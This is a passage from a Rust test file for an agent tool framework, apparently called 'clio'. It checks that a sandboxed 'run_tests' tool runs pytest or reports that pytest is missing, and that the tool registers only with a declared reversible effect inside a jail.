        "import importlib.util,sys;sys.exit(0 if importlib.util.find_spec('pytest') else 3)",
    );
    let r = (run_tests_tool().run)(&s, &json!({"runner": "pytest"}));
    if have.success() {
        let r = r.unwrap();
        assert_eq!(r["passed"], true, "{r}");
        assert!(!s.root().join(".pytest_cache").exists());
    } else {
        let e = r.unwrap_err().to_string();
        assert!(e.contains("pytest is not installed"), "{e}");
        eprintln!("pytest is not installed here: only the error path was tested");
    }
}

#[test]
fn the_registry_takes_run_tests_only_with_a_declared_effect() {
    let mut r = Registry::new();
    let t = run_tests_tool();
    assert_eq!(t.effect, Some(clio_core::Effect::LocalReversible));
    if Jail::detect().is_ok() {
        clio_node::register_run_tests(&mut r).unwrap();
        assert!(r.get("run_tests").is_some());
        assert!(r.visible().iter().any(|t| t.name == "run_tests"));
    } else {
        assert!(clio_node::register_run_tests(&mut r).is_err());
    }
}
